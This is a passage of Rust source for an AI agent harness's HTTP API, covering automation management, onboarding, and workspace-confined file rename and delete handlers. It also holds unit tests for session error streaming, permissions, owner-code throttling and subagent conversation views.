    format!("{base}-{}", chrono::Utc::now().timestamp_millis())
}

pub async fn save_automation(
    State(state): State<AppState>,
    Json(mut automation): Json<crate::automation::Automation>,
) -> Result<Json<crate::automation::Automation>, (StatusCode, Json<serde_json::Value>)> {
    automation.name = automation.name.trim().to_string();
    automation.prompt = automation.prompt.trim().to_string();
    if automation.created_at.trim().is_empty() {
        automation.created_at = chrono::Local::now().to_rfc3339();
    }
    let mut conf = state.config.write().await;
    // The id is chosen under the SAME lock that stores it, so two concurrent
    // saves of same-named automations cannot both pick `auto-dup`.
    if automation.id.trim().is_empty() {
        automation.id = unique_automation_id(
            &automation.name,
            conf.automations.iter().map(|a| a.id.as_str()),
        );
    }
    // Validate before mutating: a rejected body must leave the stored list
    // exactly as it was.
    crate::automation::validate(&automation)
        .map_err(|e| json_api_error(StatusCode::BAD_REQUEST, e))?;

    if let Some(existing) = conf.automations.iter_mut().find(|a| a.id == automation.id) {
        let last_run = existing.last_run_at.clone();
        let run_count = existing.run_count;
        *existing = automation.clone();
        existing.last_run_at = last_run;
        existing.run_count = run_count;
    } else {
        conf.automations.push(automation.clone());
    }
    drop(conf);
    state.bump_config_revision().await;
    state.persist_config().await;
    Ok(Json(automation))
}

/// `DELETE /api/automations/:id`
pub async fn delete_automation(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let removed = {
        let mut conf = state.config.write().await;
        let before = conf.automations.len();
        conf.automations.retain(|a| a.id != id);
        conf.automations.len() != before
    };
    if !removed {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Automation not found".to_string())));
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    Ok(Json(serde_json::json!({ "status": "deleted", "id": id })))
}

/// `GET /api/automations` - list automations with status, run counts and logs.
///
/// The UI renders the sidebar from this: `is_running` and the recent-run
/// counters let it show state without a second request per automation.
pub async fn list_automations(State(state): State<AppState>) -> Json<serde_json::Value> {
    // Snapshot the in-flight runs once (one lock) so every row renders from the
    // same view of the world without a lock per automation.
    let running = state.all_running_run_ids().await;
    let conf = state.config.read().await;
    let items: Vec<serde_json::Value> = conf
        .automations
        .iter()
        .map(|a| {
            let runs = running.get(&a.id).cloned().unwrap_or_default();
            serde_json::json!({
                "id": a.id,
                "name": a.name,
                "description": a.description,
                "prompt": a.prompt,
                "project_id": a.project_id,
                "provider_id": a.provider_id,
                "model": a.model,
                "enabled": a.enabled,
                "trigger": a.trigger,
                // The three additions that make an automation more than a prompt
                // with a schedule. They were being dropped here and nowhere else,
                // which is the specific way a field goes invisible: the POST
                // accepts it, `save_automation` stores it, and the list projection
                // hand-writes a JSON object that simply does not mention it. The
                // round-trip then loses it, and an operator concludes the feature
                // does not work rather than that the read path forgot it.
                "script": a.script,
                "notify": a.notify,
                "handoff": a.handoff,
                "trigger_label": a.trigger.describe(),
                "created_at": a.created_at,
                "last_run_at": a.last_run_at,
                "run_count": a.run_count,
                "last_status": a.last_status,
                "is_running": !runs.is_empty(),
                "running_run_ids": runs,
                "next_due_at": a.next_due_at(chrono::Local::now())
            })
        })
        .collect();
    Json(serde_json::json!({ "automations": items }))
}

/// `PATCH /api/automations/:id` - edit an existing automation in place.
///
/// Only the fields present in the body change; everything else is preserved
/// (including `last_run_at` / `run_count`, which the scheduler owns).
pub async fn update_automation_handler(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(body): Json<serde_json::Value>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    let edit = crate::automation::AutomationEdit::from_json(&body)
        .map_err(|e| json_api_error(StatusCode::BAD_REQUEST, e))?;

    let updated = {
        let mut conf = state.config.write().await;
        let Some(existing) = conf.automations.iter_mut().find(|a| a.id == id) else {
            return Err(json_api_error(
                StatusCode::NOT_FOUND,
                format!("Automation '{id}' not found"),
            ));
        };
        // Apply to a COPY and validate it before storing: validating after the
        // in-place edit left an invalid automation in memory on a 400 (the disk
        // copy was fine, so the two disagreed until restart).
        let mut candidate = existing.clone();
        candidate.apply_edit(&edit);
        crate::automation::validate(&candidate)
            .map_err(|e| json_api_error(StatusCode::BAD_REQUEST, e))?;
        *existing = candidate.clone();
        candidate
    };

    state.reload_plugins().await;
    state.bump_config_revision().await;
    state.persist_config().await;
    Ok(Json(serde_json::json!({ "status": "updated", "automation": updated })))
}

/// `GET /api/automation/logs?automation_id=&limit=` - recent automation run logs.
pub async fn automation_logs_handler(
    State(state): State<AppState>,
    Query(q): Query<std::collections::HashMap<String, String>>,
) -> Json<serde_json::Value> {
    let limit = q
        .get("limit")
        .and_then(|v| v.parse::<usize>().ok())
        .unwrap_or(100)
        .clamp(1, 500);
    let items = match q.get("automation_id").map(|s| s.trim()).filter(|s| !s.is_empty()) {
        Some(id) => state.automation_logs_for(id, limit).await,
        None => state.automation_logs(limit).await,
    };
    Json(serde_json::json!({
        "logs": items,
        "count": items.len(),
        "automation_id": q.get("automation_id").cloned()
    }))
}

/// `GET /api/automations/:id/logs` - logs for one automation.
pub async fn automation_logs_for_handler(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Json<serde_json::Value> {
    let items = state.automation_logs_for(&id, 100).await;
    Json(serde_json::json!({
        "automation_id": id,
        "logs": items,
        "count": items.len(),
        "summary": crate::automation::summarize_logs(&items)
    }))
}

/// `POST /api/automations/:id/run` - trigger immediately.
///
/// Returns the *run* id: an automation run is a log entry, not a conversation.
pub async fn run_automation_now(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let automation = {
        let conf = state.config.read().await;
        conf.automations
            .iter()
            .find(|a| a.id == id)
            .cloned()
            .ok_or_else(|| (StatusCode::NOT_FOUND, format!("Automation '{id}' not found")))?
    };
    let trigger = automation.trigger.clone();
    // A manual run is explicit even when the automation is triggered on a schedule.
    let _ = trigger;
    let run_id = state
        .run_automation_with_trigger(automation, crate::automation::AutomationRunTrigger::Manual)
        .await
        .map_err(|e| (StatusCode::BAD_REQUEST, e))?;
    Ok(Json(serde_json::json!({
        "status": "started",
        "run_id": run_id,
        "automation_id": id
    })))
}

/// `POST /api/automations/:id/stop` - cancel a running automation run.
pub async fn stop_automation_handler(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    match state.stop_automation(&id).await {
        Ok(run_ids) => Ok(Json(serde_json::json!({
            "status": "stopping",
            "automation_id": id,
            "run_ids": run_ids
        }))),
        Err(e) => Err(ApiError::from((StatusCode::CONFLICT, e))),
    }
}
// ============================================================================
// First-run onboarding
// ============================================================================

/// `GET /api/onboarding` - what the first-run wizard should show.
pub async fn onboarding_state(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    let provider_configured = crate::config::has_usable_provider(&conf);
    let project = conf
        .projects
        .iter()
        .find(|p| p.id == conf.active_project_id)
        .or_else(|| conf.projects.first());
    Json(serde_json::json!({
        "onboarded": conf.onboarded,
        "provider_configured": provider_configured,
        "providers": conf.custom_providers.len(),
        "project_name": project.map(|p| p.name.clone()).unwrap_or_default(),
        "project_path": project.map(|p| p.path.display().to_string()).unwrap_or_default(),
        "version": env!("CARGO_PKG_VERSION"),
    }))
}

#[derive(Deserialize)]
pub struct CompleteOnboardingRequest {
    #[serde(default)]
    pub skipped: bool,
}

/// `POST /api/onboarding/complete` â€” mark the wizard as done.
pub async fn complete_onboarding(
    State(state): State<AppState>,
    Json(payload): Json<CompleteOnboardingRequest>,
) -> Json<serde_json::Value> {
    {
        let mut conf = state.config.write().await;
        conf.onboarded = true;
    }
    state.persist_config().await;
    Json(serde_json::json!({
        "status": "ok",
        "skipped": payload.skipped
    }))
}
// ============================================================================
// Filesystem rename / delete (used by the browser context menu)
// ============================================================================

#[derive(Deserialize)]
pub struct FsPathRequest {
    pub path: String,
}

#[derive(Deserialize)]
pub struct FsRenameRequest {
    pub path: String,
    pub new_name: String,
}

/// Refuse to touch a drive root or a home directory root.
fn is_protected_fs_root(path: &std::path::Path) -> bool {
    // A drive root has no parent (e.g. `C:\`) and `components().count() <= 1` on Unix.
    let has_no_parent = path.parent().is_none();
    let looks_like_drive_root = path
        .to_str()
        .map(|s| s.len() <= 3 && (s.ends_with(":\\") || s.ends_with(":/")))
        .unwrap_or(false);
    if has_no_parent || looks_like_drive_root {
        return true;
    }
    let home = std::env::var("USERPROFILE")
        .or_else(|_| std::env::var("HOME"))
        .ok()
        .map(std::path::PathBuf::from);
    if let Some(h) = home {
        if let (Ok(a), Ok(b)) = (path.canonicalize(), h.canonicalize()) {
            return a == b;
        }
    }
    false
}

/// `POST /api/filesystem/rename` â€” rename a file or folder in place.
pub async fn rename_path(
    State(state): State<AppState>,
    Json(payload): Json<FsRenameRequest>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    let raw = payload.path.trim();
    if raw.is_empty() {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Path is empty."));
    }
    let clean_name = payload.new_name.trim();
    if clean_name.is_empty()
        || clean_name.contains('/')
        || clean_name.contains('\\')
        || clean_name.contains(':')
        || clean_name == ".."
        || clean_name == "."
    {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Invalid name."));
    }
    let src = std::path::PathBuf::from(raw);
    // Confine to the workspace roots: renaming an arbitrary path is an
    // arbitrary-write primitive.
    let src = ensure_within_fs_roots(&state, &src).await?;
    if !src.exists() {
        return Err(json_api_error(StatusCode::NOT_FOUND, "Path does not exist."));
    }
    if is_protected_fs_root(&src) {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            "Refusing to rename a drive root or home directory.",
        ));
    }
    let dest = src.with_file_name(clean_name);
    if dest.exists() {
        return Err(json_api_error(
            StatusCode::CONFLICT,
            format!("'{}' already exists.", clean_name),
        ));
    }
    tokio::fs::rename(&src, &dest)
        .await
        .map_err(|e| json_api_error(StatusCode::INTERNAL_SERVER_ERROR, format!("Rename failed: {e}")))?;
    Ok(Json(serde_json::json!({
        "status": "renamed",
        "path": normalize_display_path(&dest)
    })))
}

/// `POST /api/filesystem/delete` â€” delete a file, or a folder recursively.
pub async fn delete_path(
    State(state): State<AppState>,
    Json(payload): Json<FsPathRequest>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    let raw = payload.path.trim();
    if raw.is_empty() {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Path is empty."));
    }
    let target = std::path::PathBuf::from(raw);
    // Confine to the workspace roots: a recursive delete of an arbitrary path is
    // the most destructive primitive in the whole API.
    let target = ensure_within_fs_roots(&state, &target).await?;
    if !target.exists() {
        return Err(json_api_error(StatusCode::NOT_FOUND, "Path does not exist."));
    }
    if is_protected_fs_root(&target) {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            "Refusing to delete a drive root or home directory.",
        ));
    }
    let meta = tokio::fs::metadata(&target)
        .await
        .map_err(|e| json_api_error(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()))?;
    let result = if meta.is_dir() {
        tokio::fs::remove_dir_all(&target).await
    } else {
        tokio::fs::remove_file(&target).await
    };
    result
        .map_err(|e| json_api_error(StatusCode::INTERNAL_SERVER_ERROR, format!("Delete failed: {e}")))?;
    Ok(Json(serde_json::json!({ "status": "deleted", "path": raw })))
}

#[cfg(test)]
mod round_web_rescan_tests {
    use super::*;

    // ----- SSE lag: a dropped event must be reported, not swallowed -----

    #[test]
    fn a_lagged_run_stream_reports_the_gap_as_a_warning() {
        match lagged_run_stream_event(7) {
            HarnessEvent::Warning { message } => {
                assert!(message.contains('7'), "the count must be named: {message}");
                assert!(message.to_lowercase().contains("dropped"), "{message}");
                assert!(
                    message.to_lowercase().contains("reconnect"),
                    "the client needs to be told the remedy: {message}"
                );
            }
            other => panic!("the client renders Warning; got {other:?}"),
        }
    }

    // ----- A failed turn's terminal Error must reach the live stream -----

    #[tokio::test]
    async fn a_failed_turn_delivers_its_error_to_the_stream_and_history() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let sid = "ses-terminal-error".to_string();
        let (tx, _) = state
            .create_session_with_options(
                sid.clone(),
                "terminal".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "running",
            )
            .await;
        let mut rx = tx.subscribe();

        finish_turn_failed(&state, &sid, "failed", "provider exploded".to_string()).await;

        // The bug: the Error was sent into the turn's mpsc after its drain loop
        // had ended, so no subscriber ever saw it. It must arrive on the same
        // broadcast every other event uses.
        match rx.recv().await.expect("the live stream must receive the terminal error") {
            HarnessEvent::Error { message, fatal } => {
                assert_eq!(message, "provider exploded");
                assert!(fatal);
            }
            other => panic!("expected Error, got {other:?}"),
        }
        let lock = state.sessions.read().await;
        let session = lock.get(&sid).expect("session");
        assert_eq!(session.status, "failed");
        assert!(
            matches!(session.history.last(), Some(HarnessEvent::Error { .. })),
            "the error must also be in the replay history"
        );
    }

    /// A provider auth rejection is delivered as a NON-fatal Error so the UI
    /// renders an actionable warning instead of a hard task failure.
    #[tokio::test]
    async fn an_auth_failure_is_delivered_as_a_non_fatal_error() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let sid = "ses-auth-error".to_string();
        let (tx, _) = state
            .create_session_with_options(
                sid.clone(),
                "terminal".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "running",
            )
            .await;
        let mut rx = tx.subscribe();

        finish_turn_failed_with_fatal(
            &state,
            &sid,
            "failed",
            "The provider rejected the request's credentials.".to_string(),
            false,
        )
        .await;

        match rx.recv().await.expect("the live stream must receive the soft error") {
            HarnessEvent::Error { message, fatal } => {
                assert!(message.contains("credentials"), "{message}");
                assert!(!fatal, "an auth rejection must not be fatal");
            }
            other => panic!("expected Error, got {other:?}"),
        }
        let lock = state.sessions.read().await;
        let session = lock.get(&sid).expect("session");
        assert_eq!(session.status, "failed", "the session must still settle");
    }

    // ----- Automation ids and edits -----

    #[test]
    fn duplicate_automation_names_get_distinct_ids() {
        let first = unique_automation_id("Dup", std::iter::empty());
        assert_eq!(first, "auto-dup");
        let second = unique_automation_id("DUP", [first.as_str()].into_iter());
        assert_eq!(second, "auto-dup-2", "the second save must not replace the first");
        let third =
            unique_automation_id("dup", [first.as_str(), second.as_str()].into_iter());
        assert_eq!(third, "auto-dup-3");
        // A name with nothing slug-able still gets a usable id.
        assert!(unique_automation_id("***", std::iter::empty()).starts_with("auto-"));
    }

    #[tokio::test]
    async fn a_rejected_automation_edit_leaves_the_stored_one_untouched() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        {
            let mut conf = state.config.write().await;
            conf.automations.push(crate::automation::Automation {
                id: "bad".to_string(),
                name: "Bad".to_string(),
                prompt: "p".to_string(),
                // Invalid, as a hand-edited or legacy config can be.
                trigger: crate::automation::AutomationTrigger::Cron {
                    expr: "* * *".to_string(),
                },
                ..Default::default()
            });
        }
        let res = update_automation_handler(
            axum::extract::State(state.clone()),
            axum::extract::Path("bad".to_string()),
            Json(serde_json::json!({ "name": "Renamed" })),
        )
        .await;
        assert!(res.is_err(), "an edit that leaves the automation invalid must be refused");
        let conf = state.config.read().await;
        assert_eq!(
            conf.automations[0].name, "Bad",
            "a refused edit must not be half-applied to the in-memory config"
        );
    }

    // ----- Permission policy: a rejected save must change nothing -----

    #[tokio::test]
    async fn a_rejected_permission_save_changes_nothing() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let (before_mode, before_bash) = {
            let conf = state.config.read().await;
            (conf.permissions.mode, conf.permissions.bash_policy)
        };
        let res = update_permissions(
            axum::extract::State(state.clone()),
            axum::http::HeaderMap::new(),
            Json(UpdatePermissionsRequest {
                mode: Some("yolo".to_string()),
                bash_policy: Some("not-a-level".to_string()),
                ..Default::default()
            }),
        )
        .await;
        match res {
            Err(e) => assert_eq!(e.status, StatusCode::BAD_REQUEST),
            Ok(_) => panic!("an unknown policy must be refused"),
        }
        let conf = state.config.read().await;
        assert_eq!(
            conf.permissions.mode, before_mode,
            "the mode was applied before the later field failed to parse"
        );
        assert_eq!(conf.permissions.bash_policy, before_bash);
    }

    // ----- Owner door: remote attempts must not burn the local throttle -----

    #[tokio::test]
    async fn a_remote_owner_attempt_cannot_lock_the_local_door() {
        let db = crate::db::HarnessDb::open_in_memory().expect("in-memory db");
        let mut state = AppState::new(crate::config::HarnessConfig::default());
        state.db = Some(db);
        owner_throttle::record_success(OWNER_THROTTLE_KEY);
        let remote = Some(ConnectInfo(std::net::SocketAddr::from(([10, 0, 0, 7], 5000))));
        for _ in 0..(owner_throttle::MAX_FAILURES + 2) {
            let res = auth_owner(
                axum::extract::State(state.clone()),
                remote.clone(),
                Json(OwnerCodeRequest {
                    code: "123456789012345678901234".to_string(),
                }),
            )
            .await;
            assert!(res.is_err(), "a remote caller can never redeem a code");
        }
        assert_eq!(
            owner_throttle::check(OWNER_THROTTLE_KEY),
            0,
            "an unauthenticated remote caller must not be able to lock the owner out"
        );
    }

    // ----- A steered finished run is a conflict, not a fake success -----

    #[tokio::test]
    async fn steering_a_finished_run_is_a_conflict() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let (tx, _) = broadcast::channel(8);
        {
            let mut runs = state.server_runs.write().await;
            runs.insert(
                "run-done".to_string(),
                crate::state::ServerRunHandle {
                    run_id: "run-done".to_string(),
                    session_id: "s".to_string(),
                    status: "completed".to_string(),
                    cancel_notify: Arc::new(tokio::sync::Notify::new()),
                    steer_inbox: Arc::new(TokioMutex::new(VecDeque::new())),
                    event_tx: tx,
                    history: Vec::new(),
                    history_bytes: 0,
                    updated_messages: None,
                    final_answer: None,
                    error: None,
                    finished_at: None,
                },
            );
        }
        let res = steer_server_run(
            axum::extract::State(state),
            axum::extract::Path("run-done".to_string()),
            axum::http::HeaderMap::new(),
            None,
            Json(SteerServerRunRequest {
                content: "keep going".to_string(),
            }),
        )
        .await;
        match res {
            Err(e) => assert_eq!(e.status, StatusCode::CONFLICT),
            Ok(_) => panic!("steering a finished run must not answer success"),
        }
    }

    // ----- The folder picker must not advertise an "up" it would refuse -----

    #[tokio::test]
    async fn the_folder_picker_does_not_offer_a_parent_outside_the_workspace() {
        let dir = std::env::temp_dir().join(format!("harness-browse-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let mut cfg = crate::config::HarnessConfig::default();
        cfg.sandbox_root = dir.clone();
        let state = AppState::new(cfg);
        let res = browse_filesystem(
            axum::extract::State(state),
            axum::extract::Query(BrowseQuery {
                path: Some(dir.display().to_string()),
                strict: Some(true),
            }),
        )
        .await
        .expect("the sandbox root is listable");
        assert!(
            res.0.parent_path.is_none(),
            "the parent of the sandbox is outside the workspace and must not be offered: {:?}",
            res.0.parent_path
        );
    }

    // ----- The composer path enforces the same prompt cap as creation -----

    #[tokio::test]
    async fn the_composer_refuses_a_prompt_over_the_application_limit() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let sid = "ses-too-big".to_string();
        state
            .create_session_with_options(
                sid.clone(),
                "big".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "idle",
            )
            .await;
        let res = send_session_message(
            axum::extract::State(state),
            axum::extract::Path(sid),
            axum::http::HeaderMap::new(),
            None,
            Json(SendMessageRequest {
                content: "x".repeat(MAX_TASK_CHARS + 1),
                attachments: Vec::new(),
                mode: None,
                mock: None,
                slash_command: None,
                slash_args: None,
            }),
        )
        .await;
        match res {
            Err(e) => assert_eq!(e.status, StatusCode::PAYLOAD_TOO_LARGE),
            Ok(_) => panic!("an oversized prompt must be refused before a turn starts"),
        }
    }

    // ----- A key with no owner would be dead on arrival -----

    #[tokio::test]
    async fn an_accountless_caller_cannot_mint_an_orphan_key() {
        let db = crate::db::HarnessDb::open_in_memory().expect("in-memory db");
        let mut state = AppState::new(crate::config::HarnessConfig::default());
        state.db = Some(db);
        let res = create_api_key(
            axum::extract::State(state),
            axum::http::HeaderMap::new(),
            Some(axum::Extension(crate::accounts::Principal::LocalTrusted)),
            Json(CreateApiKeyRequest {
                name: "orphan".to_string(),
                capabilities: vec!["view".to_string()],
                expires_in_secs: None,
            }),
        )
        .await;
        match res {
            Err(e) => assert_eq!(e.status, StatusCode::BAD_REQUEST),
            Ok(_) => panic!("a key nobody owns can never authenticate and must be refused"),
        }
    }
}

#[cfg(test)]
mod worker_conversation_tests {
    use super::*;
    use crate::engine::swarm::{TaskDraft, TaskUpdate};

    /// One session with a worker, a task it owns (with a structured result),
    /// board traffic in both directions, and update lines in the history.
    async fn seeded_state() -> (AppState, String) {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let sid = "ses-worker-view".to_string();
        state
            .create_session_with_options(
                sid.clone(),
                "swarm".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "running",
            )
            .await;
        let swarm = state.get_or_create_swarm(&sid).await;
        swarm
            .register_subagent("sub_a", "researcher", "read the docs", Some("coordinator".into()))
            .await;
        swarm.set_subagent_model("sub_a", Some("mock/model-a".into())).await;
        // The done-gate requires an independent, KNOWN verifier: register the
        // one the task below names as its acceptance check.
        swarm
            .register_subagent("verifier", "verifier", "acceptance check", Some("coordinator".into()))
            .await;

        let task = swarm
            .create_task(TaskDraft {
                title: "Docs dig".to_string(),
                deliverable: "a summary".to_string(),
                contract: "the summary names the API".to_string(),
                owned_files: vec!["docs/api.md".to_string()],
                created_by: "coordinator".to_string(),
                ..Default::default()
            })
            .await
            .expect("task");
        swarm.claim_task(&task.id, "sub_a").await.expect("claim");
        swarm
            .update_task(
                &task.id,
                "sub_a",
                false,
                TaskUpdate {
                    status: Some("done".to_string()),
                    result: Some(TaskResult {
                        status: "done".to_string(),
                        files_changed: vec!["docs/api.md".to_string()],
                        tests_run: vec!["cargo test --lib".to_string()],
                        acceptance_notes: "the summary names the API".to_string(),
                        ..Default::default()
                    }),
                    verified_by: Some("verifier".to_string()),
                    ..Default::default()
                },
            )
            .await
            .expect("update");

        // Both directions, in order, with an update between them. Each board
        // post is mirrored into the history exactly as the live pipeline does,
        // because that mirror is what orders updates against posts.
        let own = swarm
            .post_message("sub_a", Some("coordinator".into()), "found it")
            .await;
        state.emit_session_event(&sid, own.to_event()).await;
        state
            .emit_session_event(
                &sid,
                HarnessEvent::SubagentUpdate {
                    subagent_id: "sub_a".into(),
                    role: "researcher".into(),
                    status: "running".into(),
                    delta_kind: "tool_start".into(),
                    content: "Running grep".into(),
                },
            )
            .await;
        let answer = swarm
            .post_message("coordinator", Some("sub_a".into()), "good, continue")
            .await;
        state.emit_session_event(&sid, answer.to_event()).await;
        // Not this worker's conversation, and an update for a different worker.
        let peer = swarm
            .post_message("sub_b", Some("coordinator".into()), "other worker")
            .await;
        state.emit_session_event(&sid, peer.to_event()).await;
        state
            .emit_session_event(
                &sid,
                HarnessEvent::SubagentUpdate {
                    subagent_id: "sub_b".into(),
                    role: "writer".into(),
                    status: "running".into(),
                    delta_kind: "message".into(),
                    content: "not sub_a".into(),
                },
            )
            .await;
        (state, sid)
    }

    #[tokio::test]
    async fn the_sub_conversation_has_info_timeline_and_result() {
        let (state, sid) = seeded_state().await;
        let res = get_subagent_conversation(
            axum::extract::State(state),
            axum::extract::Path((sid, "sub_a".to_string())),
        )
        .await
        .expect("the live worker resolves");
        let body = res.0;

        assert_eq!(body.info.id, "sub_a");
        assert_eq!(body.info.role, "researcher");
        assert_eq!(body.info.model.as_deref(), Some("mock/model-a"));
        assert!(!body.info.started_at.is_empty(), "the header carries a start time");
        assert_eq!(body.info.task_title.as_deref(), Some("Docs dig"));
        assert_eq!(body.info.task_status.as_deref(), Some("done"));
        assert_eq!(body.info.verified_by.as_deref(), Some("verifier"));
        assert!(!body.info.retired);

        let result = body.result.expect("the task result is part of the view");
        assert_eq!(result.status, "done");
        assert_eq!(result.files_changed, vec!["docs/api.md".to_string()]);

        let contents: Vec<&str> = body.messages.iter().map(|m| m.content.as_str()).collect();
        assert!(contents.iter().any(|c| c.contains("found it")), "the worker's own post");
        assert!(contents.iter().any(|c| c.contains("good, continue")), "the message to it");
        assert!(contents.iter().any(|c| c.contains("Running grep")), "its update line");
        assert!(!contents.iter().any(|c| c.contains("other worker")), "a peer's post is not its conversation");
        assert!(!contents.iter().any(|c| c.contains("not sub_a")), "another worker's update is not its conversation");

        // Arrival order: own post, update, the answer.
        let pos = |needle: &str| contents.iter().position(|c| c.contains(needle)).unwrap();
        assert!(pos("found it") < pos("Running grep"), "the update came after the first post");
        assert!(pos("Running grep") < pos("good, continue"), "the answer came after the update");
    }

    /// The recorded event log rides along additively: `events` carries the
    /// real child events (task, tool args, tool output) while `messages`
    /// keeps the digest shape existing consumers read.
    #[tokio::test]
    async fn the_sub_conversation_carries_the_recorded_event_log() {
        let (state, sid) = seeded_state().await;
        let swarm = state.get_session_swarm(&sid).await.expect("swarm");
        swarm
            .record_subagent_event(
                "sub_a",
                HarnessEvent::UserMessage {
                    turn_id: 0,
                    content: "read the docs".into(),
                    attachments: Vec::new(),
                    timestamp: "2026-12-15T00:00:00+01:00".into(),
                },
            )
            .await;
        swarm
            .record_subagent_event(
                "sub_a",
                HarnessEvent::ToolCallStarted {
                    call_id: "c9".into(),
                    tool: "bash".into(),
                    args: serde_json::json!({ "command": "echo recorded" }),
                },
            )
            .await;
        swarm
            .record_subagent_event(
                "sub_a",
                HarnessEvent::ToolCallFinished {
                    call_id: "c9".into(),
                    tool: "bash".into(),
                    success: true,
                    output: "recorded\n".into(),
                    duration_ms: 7,
                    truncated: false,
                },
            )
            .await;

        let body = get_subagent_conversation(
            axum::extract::State(state),
            axum::extract::Path((sid, "sub_a".to_string())),
        )
        .await
        .expect("the live worker resolves")
        .0;

        assert_eq!(body.events.len(), 3);
        match &body.events[0] {
            HarnessEvent::UserMessage { content, .. } => assert_eq!(content, "read the docs"),
            other => panic!("expected UserMessage, got {other:?}"),
        }
        match &body.events[1] {
            HarnessEvent::ToolCallStarted { args, .. } => {
                assert_eq!(args["command"], "echo recorded")
            }
            other => panic!("expected ToolCallStarted, got {other:?}"),
        }
        match &body.events[2] {
            HarnessEvent::ToolCallFinished { output, .. } => assert_eq!(output, "recorded\n"),
            other => panic!("expected ToolCallFinished, got {other:?}"),
        }
        assert!(!body.info.truncated);
        // The digest shape is unchanged for old consumers.
        assert!(
            body.messages
                .iter()
                .any(|m| m.kind == "update" && m.content.contains("Running grep")),
            "messages keep the digest timeline"
        );
        // And the wire shape really carries the additive key.
        let wire = serde_json::to_value(&body).expect("serializes");
        let events = wire["events"].as_array().expect("events array");
        assert_eq!(events.len(), 3);
        assert_eq!(events[0]["type"], "UserMessage");
        assert!(wire["messages"].is_array());
        assert!(wire["info"].is_object());
    }

    /// A saturated log flips `info.truncated`, and a retired worker's log
    /// is still served from its finished record.
    #[tokio::test]
    async fn a_retired_workers_events_survive_and_truncation_is_reported() {
        let (state, sid) = seeded_state().await;
        let swarm = state.get_session_swarm(&sid).await.expect("swarm");
        // Past the 500-event cap, so the log must report the drop.
        for i in 0..505 {
            swarm
                .record_subagent_event(
                    "sub_a",
                    HarnessEvent::ThoughtDelta {
                        delta: format!("d{i}"),
                    },
                )
                .await;
        }
        swarm
            .update_subagent_status("sub_a", "completed", None)
            .await;
        swarm.retire_subagent("sub_a").await.expect("retires");

        let body = get_subagent_conversation(
            axum::extract::State(state),
            axum::extract::Path((sid, "sub_a".to_string())),
        )
        .await
        .expect("the retired worker resolves")
        .0;

        assert!(body.info.retired);
        assert!(body.info.truncated, "the log bound is reported");
        assert_eq!(body.events.len(), 500);
        match &body.events[0] {
            HarnessEvent::ThoughtDelta { delta } => assert_eq!(delta, "d5"),
            other => panic!("expected ThoughtDelta, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn an_unknown_worker_or_session_is_404() {
        let (state, sid) = seeded_state().await;
        let err = get_subagent_conversation(
            axum::extract::State(state.clone()),
            axum::extract::Path((sid.clone(), "sub_missing".to_string())),
        )
        .await
        .err()
        .expect("an unknown worker must not resolve");
        assert_eq!(err.status, StatusCode::NOT_FOUND);

        let err = get_subagent_conversation(
            axum::extract::State(state),
            axum::extract::Path(("ses_nope".to_string(), "sub_a".to_string())),
        )
        .await
        .err()
        .expect("an unknown session must not resolve");
        assert_eq!(err.status, StatusCode::NOT_FOUND);
    }

    #[tokio::test]
    async fn a_worker_of_another_session_is_never_leaked() {
        let (state, sid) = seeded_state().await;
        // A second session with a worker of its own, and wording only it has.
        let other = "ses-worker-view-2".to_string();
        state
            .create_session_with_options(
                other.clone(),
                "other swarm".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "running",
            )
            .await;
        let other_swarm = state.get_or_create_swarm(&other).await;
        other_swarm
            .register_subagent("sub_x", "writer", "write the notes", None)
            .await;
        other_swarm
            .post_message("sub_x", Some("coordinator".into()), "second session secret")
            .await;

        // From the first session, the second session's worker is a 404.
        let err = get_subagent_conversation(
            axum::extract::State(state.clone()),
            axum::extract::Path((sid.clone(), "sub_x".to_string())),
        )
        .await
        .err()
        .expect("another session's worker must not resolve");
        assert_eq!(err.status, StatusCode::NOT_FOUND);

        // And the first session's view never carries the second's words.
        let body = get_subagent_conversation(
            axum::extract::State(state),
            axum::extract::Path((sid, "sub_a".to_string())),
        )
        .await
        .expect("own worker")
        .0;
        assert!(!body.messages.iter().any(|m| m.content.contains("second session secret")));
    }
}

#[cfg(test)]
mod server_scope_and_admin_race_tests {
    use super::*;
    use crate::accounts::{AccountRole, Principal};

    /// A signed-in account restricted to `scope`.
    fn scoped(scope: &[&str]) -> Principal {
        Principal::Account {
            account_id: "acct-scoped".to_string(),
            username: "scoped".to_string(),
            role: AccountRole::Operator,
            server_scope: scope.iter().map(|s| s.to_string()).collect(),
        }
    }

    #[test]
    fn a_scoped_principal_is_refused_on_another_server_and_allowed_on_its_own() {
        let p = scoped(&["s1"]);
